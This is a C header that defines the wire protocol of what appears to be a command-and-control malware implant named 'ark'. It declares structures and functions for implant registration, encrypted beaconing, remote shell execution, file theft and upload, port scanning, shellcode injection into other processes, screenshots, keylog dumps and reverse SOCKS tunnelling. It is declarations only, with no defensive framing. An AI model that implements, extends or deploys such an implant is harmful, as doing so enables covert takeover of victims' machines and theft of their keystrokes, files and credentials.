#ifndef ARK_PB_C2_H
#define ARK_PB_C2_H

#include <stddef.h>
#include <stdint.h>
#include "ark/pb_task_types.h"
#include "ark/socks.h"
#include "ark/types.h"

/* Fits in the 1 MiB beacon body after protobuf and AES-GCM framing. */
#define ARK_MAX_FILE_SIZE ((1u << 20) - (64u << 10))
#define ARK_MAX_PORTS     1024

/* Protocol decoder caps (DoS / OOM guard) */
#define ARK_MAX_BEACON_TASKS       64
#define ARK_MAX_TASK_DATA_LEN      (16u << 20)  /* 16 MiB per task data blob */
#define ARK_MAX_ENCRYPTED_TASKS    (32u << 20)  /* 32 MiB encrypted payload */

typedef struct ark_register_msg {
    char     implant_id[128];
    char     hostname[256];
    char     username[256];
    char     os[32];
    char     arch[32];
    uint32_t pid;
    char     integrity_level[32];
    int64_t  timestamp;
    uint8_t  hmac[32];
    size_t   hmac_len;
} ark_register_msg;

typedef struct ark_register_resp {
    int      success;
    char     session_id[64];
    int64_t  next_checkin_ms;
    uint8_t *encrypted_session_key;
    size_t   encrypted_session_key_len;
} ark_register_resp;

typedef struct ark_beacon_msg {
    char     implant_id[128];
    char     session_id[64];
    int64_t  timestamp;
    uint8_t  hmac[32];
    size_t   hmac_len;
    uint8_t *encrypted_results;
    size_t   encrypted_results_len;
} ark_beacon_msg;

typedef struct ark_beacon_resp {
    ark_task *tasks;
    size_t       task_count;
    int64_t      next_checkin_ms;
    int          terminate;
    uint8_t     *encrypted_tasks;
    size_t       encrypted_tasks_len;
} ark_beacon_resp;

typedef struct ark_shell_task {
    char command[4096];
} ark_shell_task;

typedef struct ark_sleep_task {
    int64_t sleep_ms;
    int32_t jitter_pct;
} ark_sleep_task;

typedef struct ark_file_download_task {
    char remote_path[1024];
} ark_file_download_task;

typedef struct ark_file_upload_task {
    char     remote_path[1024];
    uint8_t *data;
    size_t   data_len;
} ark_file_upload_task;

typedef struct ark_process_info {
    uint32_t pid;
    uint32_t ppid;
    char     name[260];
} ark_process_info;

typedef struct ark_process_kill_task {
    uint32_t pid;
} ark_process_kill_task;

typedef struct ark_net_interface {
    char     name[256];
    char     mac[32];
    uint32_t mtu;
    int      up;
    char   **addresses;
    size_t   address_count;
} ark_net_interface;

typedef struct ark_portscan_task {
    char      target[256];
    uint32_t  ports[ARK_MAX_PORTS];
    size_t    port_count;
    uint32_t  timeout_ms;
    uint32_t  threads;
} ark_portscan_task;

typedef struct ark_port_result {
    char     host[256];
    uint32_t port;
    int      open;
    char     service[256];
} ark_port_result;

typedef struct ark_inject_task {
    char     method[64];
    uint32_t target_pid;
    uint8_t *shellcode;
    size_t   shellcode_len;
} ark_inject_task;

int ark_pb_encode_register(const ark_register_msg *m, uint8_t **out, size_t *out_len);
int ark_pb_decode_register_resp(const uint8_t *in, size_t in_len, ark_register_resp *m);
void ark_pb_free_register_resp(ark_register_resp *m);

int ark_pb_encode_beacon(const ark_beacon_msg *m, uint8_t **out, size_t *out_len);
int ark_pb_decode_beacon_resp(const uint8_t *in, size_t in_len, ark_beacon_resp *m);
void ark_pb_free_beacon_resp(ark_beacon_resp *m);

/* results field 1; optional reverse SOCKS frames field 2 (may be NULL/0). */
int ark_pb_encode_results_payload(ark_task_result *results, size_t count,
    const ark_socks_frame *socks, size_t socks_count,
    uint8_t **out, size_t *out_len);
/* tasks field 1; socks_frames field 2 (socks may be NULL if none). */
int ark_pb_decode_tasks_payload(const uint8_t *in, size_t in_len,
    ark_task **tasks, size_t *count,
    ark_socks_frame **socks, size_t *socks_count);
void ark_pb_free_tasks(ark_task *tasks, size_t count);

int ark_pb_encode_socks_frame(const ark_socks_frame *f, uint8_t **out, size_t *out_len);
int ark_pb_decode_socks_frame(const uint8_t *in, size_t in_len, ark_socks_frame *f);

int ark_pb_decode_shell_task(const uint8_t *in, size_t in_len, ark_shell_task *t);
int ark_pb_encode_shell_result(const char *stdout_s, const char *stderr_s, int32_t exit_code, uint8_t **out, size_t *out_len);
int ark_pb_decode_sleep_task(const uint8_t *in, size_t in_len, ark_sleep_task *t);
int ark_pb_encode_task_result(const ark_task_result *r, uint8_t **out, size_t *out_len);

int ark_pb_decode_file_download_task(const uint8_t *in, size_t in_len, ark_file_download_task *t);
int ark_pb_decode_file_upload_task(const uint8_t *in, size_t in_len, ark_file_upload_task *t);
void ark_pb_free_file_upload_task(ark_file_upload_task *t);
int ark_pb_encode_file_download_result(const char *filename, const uint8_t *data, size_t data_len, uint8_t **out, size_t *out_len);
int ark_pb_encode_file_upload_result(int success, uint8_t **out, size_t *out_len);

int ark_pb_decode_process_kill_task(const uint8_t *in, size_t in_len, ark_process_kill_task *t);
int ark_pb_encode_process_list_result(const ark_process_info *procs, size_t count, uint8_t **out, size_t *out_len);
int ark_pb_encode_process_kill_result(int success, uint8_t **out, size_t *out_len);

int ark_pb_encode_net_ifconfig_result(const ark_net_interface *ifaces, size_t count, uint8_t **out, size_t *out_len);
void ark_pb_free_net_ifconfig_result(ark_net_interface *ifaces, size_t count);
int ark_pb_decode_portscan_task(const uint8_t *in, size_t in_len, ark_portscan_task *t);
int ark_pb_encode_portscan_result(const ark_port_result *ports, size_t count, uint8_t **out, size_t *out_len);

int ark_pb_decode_inject_task(const uint8_t *in, size_t in_len, ark_inject_task *t);
void ark_pb_free_inject_task(ark_inject_task *t);
int ark_pb_encode_inject_result(int success, uint32_t pid, uint32_t tid, uint8_t **out, size_t *out_len);
int ark_pb_encode_screenshot_result(const uint8_t *img, size_t img_len, uint32_t w, uint32_t h, uint8_t **out, size_t *out_len);
int ark_pb_encode_keylog_dump_result(const void *entries, size_t count, uint8_t **out, size_t *out_len);
int ark_pb_encode_socks_start_result(int success, uint32_t port, uint8_t **out, size_t *out_len);
int ark_pb_encode_socks_stop_result(int success, uint8_t **out, size_t *out_len);
int ark_pb_encode_peload_result(int success, const uint8_t *output, size_t output_len, uint8_t **out, size_t *out_len);

#endif